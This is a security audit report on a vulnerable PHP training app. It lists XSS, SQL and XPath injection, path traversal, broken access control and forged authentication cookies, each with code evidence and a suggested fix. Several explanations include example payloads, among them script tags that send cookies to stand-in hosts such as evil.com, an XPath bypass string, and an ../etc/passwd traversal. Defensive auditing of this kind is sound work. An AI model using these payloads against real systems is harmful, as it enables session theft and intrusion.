
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` (copied into `$resource`) are interpolated directly into an HTML string that is appended to `$this->htmlContent` (line 87) and rendered to the victim's browser, with no HTML-encoding or output escaping. An attacker can submit `user` or `resource` values containing `<script>...</script>` or event-handler payloads (e.g. `resource=<img src=x onerror=alert(document.cookie)>`), causing arbitrary JavaScript execution in the context of any user who triggers or is tricked into triggering the request. This can lead to session cookie theft, credential harvesting, or actions performed under the victim's session.

### [MEDIUM] Broken access control — arbitrary user identity accepted from client without authentication
- **File**: `challenges/single/AccessControlMatrix/index.php:67-81`
- **CWE**: CWE-285 / CWE-862
- **Evidence**:
```php
if (isset($_POST['user'])) {
    $userId = $this->getUserId($_POST['user']);
    $resource = $_POST['resource'];
    ...
    if (\jf::Check($resource, $userId)) {
        $string .= "<span class='text-success'>Access Granted</span></h4>";
        if ($resource == "account_manager" && $userId != ($this->getUserId("Mark"))) {
            $this->setCompleted(true);
        }
```
- **Explanation**: The authorization decision (`\jf::Check($resource, $userId)`) is made entirely on a user-supplied, unauthenticated value: the client chooses which "user" to act as via `$_POST['user']`, and the server performs no verification that the requester is that user or is authenticated at all. Any client can impersonate any of the seeded users (John, Shivam, Larry, Mark) by name and thereby obtain the permissions of whatever role that user holds (e.g. requesting `account_manager` as `Mark` bypasses the role restriction entirely). This is a classic missing-server-side-authorization flaw: the access control matrix is enforced against an attacker-controlled identity, so the restriction provides no actual security boundary, and sensitive resources can be accessed by any unauthenticated requester.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization on user deletion (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` action never verifies that the requester is authenticated or has an admin role. If no session exists, `$loggedUser` is `null`, so any non-empty `$_POST['user']` passes the `== $loggedUser` self-check, and `getRole(null)` returns no row so the role check never blocks the deletion. An unauthenticated attacker can simply POST `action=Delete&user=<id>` to delete arbitrary user records. Even for logged-in users, an `employee` (who is only shown a "View" button in the UI) can delete any other user by tampering with the `action` parameter — the authorization decision is made by the client-side UI, not the server. Impact: complete destruction of the user table's records by any anonymous attacker.

### [HIGH] Insecure direct object reference exposing sensitive user data (PII / credit cards)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `202-244`)
- **CWE**: CWE-639
- **Evidence**:
```php
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
}
```
```php
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: The `View` action fetches and renders the record of whatever `user` id is supplied in the POST body, with no check that the id belongs to the logged-in user or that the user's role permits viewing others. Any authenticated user (e.g., an `employee`, whose UI only shows their own record) can tamper with the `user` parameter to retrieve any other user's street address, phone, salary, credit card number, and credit limit. Additionally, no login is enforced before `showScreen3()` is reached via this branch, so even an unauthenticated request with `action=View&user=<id>` dumps the record.

### [MEDIUM] Plaintext password storage
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:301-321`
- **CWE**: CWE-256
- **Evidence**:
```php
"CREATE TABLE ".self::TABLE_NAME. "(id int not null auto_increment primary key,
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
...
('admin', 'John', 'Wayne', 'john', '129 Third St',
'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: Passwords are stored in the database in cleartext (e.g., admin password `john`) and compared directly against user input in `validateLogin()`. Any read access to the database (SQL injection elsewhere, backup leak, error-based disclosure) immediately compromises all credentials, including the `admin` account, which in turn grants the delete privileges above. Passwords should be stored as salted hashes (e.g., `password_hash()`).

### [LOW] No CSRF protection on state-changing actions
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:83-107`
- **CWE**: CWE-352
- **Evidence**:
```php
} elseif (isset($_POST['action'])) {    //Form of screen 2
    if ($_POST['action'] == "Logout") {
        $this->logout();

    } elseif ($_POST['action'] == "View") {
        ...
    } elseif ($_POST['action'] == "Delete") {
```
- **Explanation**: The forms rendered in `showScreen1`/`showScreen2` contain no CSRF token, and the `Delete`/`Logout` handlers perform no origin or token validation. An attacker can craft a page that auto-submits a POST to this endpoint while a victim is logged in, silently deleting arbitrary user accounts or logging the victim out. Impact is moderated by the fact that deletion is already possible unauthenticated (see the finding above), but the CSRF weakness affects any authenticated, role-restricted flow.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Authentication bypass via fail-open exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The authentication logic fails *open*: if any exception is thrown during credential validation, the `catch` block treats the user as successfully authenticated (`setCompleted(true)`) and, critically, does **not** delete the session data saved at line 76 (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])`). An attacker can force an exception without knowing the credentials — e.g., by submitting the login form with the `password` parameter removed entirely (line 79 then accesses `$_POST['password']`, which raises an error under an error-handler-to-exception setup), or by manipulating parameter length/type. The result is a logged-in session for an arbitrary attacker-chosen username without any valid credentials, i.e., a complete authentication bypass.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The `$username` value — which originates directly from `$_POST['username']` (line 76) and is persisted in session data — is interpolated into the HTML response without `htmlspecialchars()` or any other output encoding. An attacker who reaches the logged-in state (trivially via the fail-open path above, which preserves an attacker-controlled username in the session) can supply a username such as `<script>document.location='//evil.com/?c='+document.cookie</script>` and have arbitrary JavaScript execute in the browser of anyone viewing the welcome page, enabling session theft or defacement.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in plain text in the source. Anyone with access to the source (or the publicly shipped code) can log in as the legitimate user with `webgoat`/`webgoat`. Credentials should be stored outside the codebase (e.g., hashed and salted in a secrets store).

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Forced browsing — unauthenticated access to protected configuration page (CWE-425)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-425
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The "configuration page" (which allows resetting the admin password) is served purely based on the user-supplied request path `$_REQUEST['__r']` matching `/conf`, with no authentication or authorization check of any kind (no session/role validation, no CSRF token). Any unauthenticated attacker can directly request a URL ending in `/conf` and reach the sensitive configuration functionality, bypassing the intended access control — the classic forced-browsing / direct-request flaw this lesson is designed to demonstrate. Impact: unauthorized access to admin-level functionality (admin password reset), leading to full account takeover in the application context.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`/`htmlentities`). An attacker can craft a page that auto-submits a form to this endpoint with `username` set to a JavaScript payload (e.g. `<script>document.location='https://evil.tld/?c='+document.cookie</script>`), executing arbitrary script in the context of the application's origin when the response is rendered — enabling session hijacking, credential theft, or defacement.

### [HIGH] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The credentials used by the password-recovery logic are hardcoded as plaintext class constants. Anyone with access to the source (public repository, deployment artifact, or via another file-disclosure bug) learns the "admin" password immediately, bypassing the recovery check entirely. Passwords must be stored only as salted hashes and fetched from a properly secured store, never embedded in code.

### [MEDIUM] No rate limiting or lockout on authentication check (brute force)
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-307
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
        // If the submission is correct
        $this->setCompleted(true);
```
- **Explanation**: The secret-question check accepts unlimited attempts with no throttling, CAPTCHA, or account lockout. Since the "favorite color" answer comes from a small enumerable set, an attacker can trivially brute-force the combination (username × color) to pass the recovery check and obtain the password. This is compounded by the fact that a failed attempt discloses nothing but also nothing prevents automated enumeration of valid usernames via differential responses.

## challenges/single/HTTPOnly/index.php

_No vulnerabilities found._

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden field (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision) / CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price used to compute the total amount charged to the user's credit card is supplied by the client (a hidden form field) and is trusted by the server without any validation against a server-side price catalog. An attacker can intercept the POST request (e.g., with a proxy or by editing the DOM) and set `price` to an arbitrary value such as `1`, causing the server to compute and accept a total of `quantity * 1` instead of the real product price. The application even treats a tampered price below 3000 as a successful transaction (`setCompleted(true)`), demonstrating a complete server-side trust of a client-controlled security/business decision. Impact: arbitrary price manipulation and financial loss in a real e-commerce context. The fix is to derive the price server-side from a product identifier and never accept the price from the client.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input rendered into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `username` POST parameter is URL-decoded and then concatenated directly into the HTML response without any output encoding (e.g., `htmlspecialchars`). An attacker can submit a payload such as `<script>document.location='//evil.com/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) as `username` and, when the resulting page is viewed, the script executes in the victim's browser session. Since the code only replaces `\n` with `<br>` and performs no other sanitization, arbitrary HTML/JavaScript is injected. Impact: session hijacking, credential theft, or defacement of the lesson page within the trusted application origin. Additionally, the raw value is what would be written to the log (the lesson's stated goal), enabling log-forgery via `%0d%0a` sequences — but the directly exploitable web vulnerability in this code is the reflected XSS.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` parameter from `$_POST['station']` (line 106) is passed unsanitized into `getWeatherInfo()` and concatenated directly into the SQL query. An attacker can submit e.g. `101 OR 1=1` (or `101 UNION SELECT ...`) to alter the query, dump arbitrary table contents, or — depending on the DB driver/permissions behind `\jf::SQL` — execute stacked queries. The result rows are then rendered back to the page, enabling full data exfiltration. The fix is to use a parameterized query (`WHERE station = ?`) instead of string concatenation.

### [MEDIUM] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is echoed back into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a POST request (e.g., via a forged auto-submitting form on an attacker-controlled site) with `station=<script>document.location='https://evil.example/?c='+document.cookie</script>` to execute arbitrary JavaScript in the victim's browser session, enabling session hijacking or defacement of the lesson page.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:84-92`
- **CWE**: CWE-22
- **Evidence**:
```php
if (isset($_POST['file'])) {

    $fileName = $_POST['file'];
    $filePath = $allowedDir.$fileName;

    if (file_exists($filePath)) {
        // Add pre tags so that file is displayed in actual format
        $this->htmlContent .= "$fileName<pre>";
        $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory path with no validation or canonicalization (no `realpath()` check, no basename restriction, no whitelist). An attacker can POST `file=../../../../etc/passwd` (or any path such as `../../index.php`) and the contents of any file readable by the web server user are returned in the HTTP response. This allows theft of application source code, configuration files containing credentials, and system files. Note the lesson's own completion check (`strpos($fileName, "/")`) confirms traversal is possible; the check itself is also flawed since `"/"` at position 0 returns `0`, which `!= false` treats loosely, but the core weakness is the missing path validation.

### [MEDIUM] Reflected XSS via `$_POST['file']` Echoed Unescaped
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw `$_POST['file']` value is concatenated into the HTML response without `htmlspecialchars()` (and the file contents read at line 92 are likewise output unescaped). An attacker can craft a POST with `file=<img src=x onerror=alert(document.cookie)>` — if `file_exists()` fails the warning branch is shown, but a value pointing at an existing file (e.g., `../../<script>...</script>` or a name matching an existing file) gets reflected. Since the payload arrives via POST, exploitation requires an attacker-controlled auto-submitting form or similar CSRF-style delivery, executing arbitrary JavaScript in the victim's session context (session hijacking, defacement, credential theft).

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
if (strpos($_POST['content'], $validLink)) {
    // If SID is present in the URL
    $this->saveSessionData(self::SESSION_LEVEL, 2);  // Stage 2
    $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
}
```
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The attacker-controlled `$_POST['content']` value is stored in the session (line 79) and later concatenated directly into the HTML response at line 148 without any HTML encoding. Any user who submits content containing `?SID=` plus a payload such as `<script>...</script>` gets arbitrary JavaScript executed in their own browser when stage 2 is rendered. Because the payload persists in the session and is re-rendered on every stage-2 page load, this is a stored (session-persisted) XSS; in a shared or multi-user rendering context it becomes a persistent XSS against other viewers.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in source and additionally disclosed in a hint string (`'Stage 3: Log in as Jane with user name jane and password tarzan'`, line 67). Anyone with access to the source code or the rendered lesson page knows the valid credentials, making the stage-3 authentication check trivially bypassable. Credentials should not be embedded in source or exposed to users.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forged authentication cookie via reversible encoding (authentication bypass)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```php
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
and the trust decision:
```php
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
    // If the cookie is correctly guessed
    $this->showWelcomeMessage(self::USERNAME3);
    $this->setCompleted(true);
}
```
- **Explanation**: The session cookie's only "protection" is a Caesar cipher (+1 per character) followed by a string reversal — both trivially reversible without any secret key. The salt (`12345`) and usernames are hardcoded constants, so the cookie value is fully predictable. An attacker who knows or guesses the username (e.g. `alice`) can compute the valid cookie offline: `strrev("alice12345" with each char incremented)` = `"54321fecjl"`-style value, set `AuthCookie` to it, and be authenticated as `alice` without ever logging in. There is no server-side session state or cryptographic MAC, so any client can forge a valid authentication cookie for any known username. Impact: complete authentication bypass / session spoofing.

### [MEDIUM] Hardcoded credentials and secret salt in source code
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (compared directly against the username constants at lines 71 and 74), and the cookie salt are hardcoded in the source. Anyone with access to the codebase (or a public repository) obtains valid login credentials (`webgoat`/`webgoat`, `owasp`/`owasp`) and the secret material needed to forge authentication cookies. Credentials and secrets should be stored outside the code (e.g. environment configuration) and passwords should be salted and hashed, not stored in plaintext constants.

### [LOW] Session cookie set without HttpOnly/Secure flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```php
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The authentication cookie is emitted with default flags — no `HttpOnly`, `Secure`, or `SameSite` attribute. It is readable by JavaScript (facilitating exfiltration via XSS) and transmittable over plaintext HTTP. The cookie call should pass attributes such as `setcookie(..., ['httponly' => true, 'secure' => true, 'samesite' => 'Strict'])`.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: Both `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without any sanitization, escaping, or use of parameterized queries (e.g., `xpath` with `XSLTParameter`/`XPathObject` binding or manual escaping of quotes). An attacker can submit `username = ' or 1=1 or '` (leaving the password arbitrary) to break out of the string literal and make the predicate always true, causing the query to return all employee records. Since the code treats `count($employees) > 1` as a successful login (`$this->setCompleted(true)` at line 78), this bypasses authentication entirely, and lines 81–88 then echo every employee's `loginID`, `accountno`, and `salary` back to the attacker — a full authentication bypass and disclosure of sensitive XML data. More advanced payloads can also use XPath functions to probe document structure and exfiltrate arbitrary nodes.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized POST input
- **File**: `challenges/single/XSS1/index.php:70-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-controlled `$_POST['pin']` value is interpolated directly into an HTML string that is appended to the page output, with no output encoding (`htmlspecialchars`) or input sanitization. An attacker can submit a request with `pin=<script>document.location='http://evil.com/?c='+document.cookie</script>` (or an `<img onerror=...>` payload) and the injected script will execute in the browser of any user who triggers/loads that response. Since the value is attacker-controlled and reflected verbatim, it enables session hijacking (stealing cookies such as the JSESSIONID referenced in the lesson hints), credential theft, or defacement. Note that `is_numeric()` does not prevent this because the check fails first and the raw value is echoed in the failure branch. Even if this is an intentionally vulnerable training lesson, the code as written is an exploitable reflected XSS.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` is stored in the database via `addMessage()` (line 65/111) without any sanitization, and later rendered into the HTML page at line 78 without HTML-encoding (`htmlspecialchars()` or equivalent). An attacker can submit a message containing a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is then executed in the browser of every user who views the lesson page. Because the payload is persisted in the database (`lesson_XSS2_messages` table), it is a stored XSS affecting all visitors until the messages are deleted, enabling session hijacking, cookie theft, credential harvesting, and malicious redirection of other users.

Note: the SQL queries themselves are not injectable — the message value is bound via a placeholder (line 111) and the table name is a class constant.

## challenges/single/XSS3/index.php

_No vulnerabilities found._
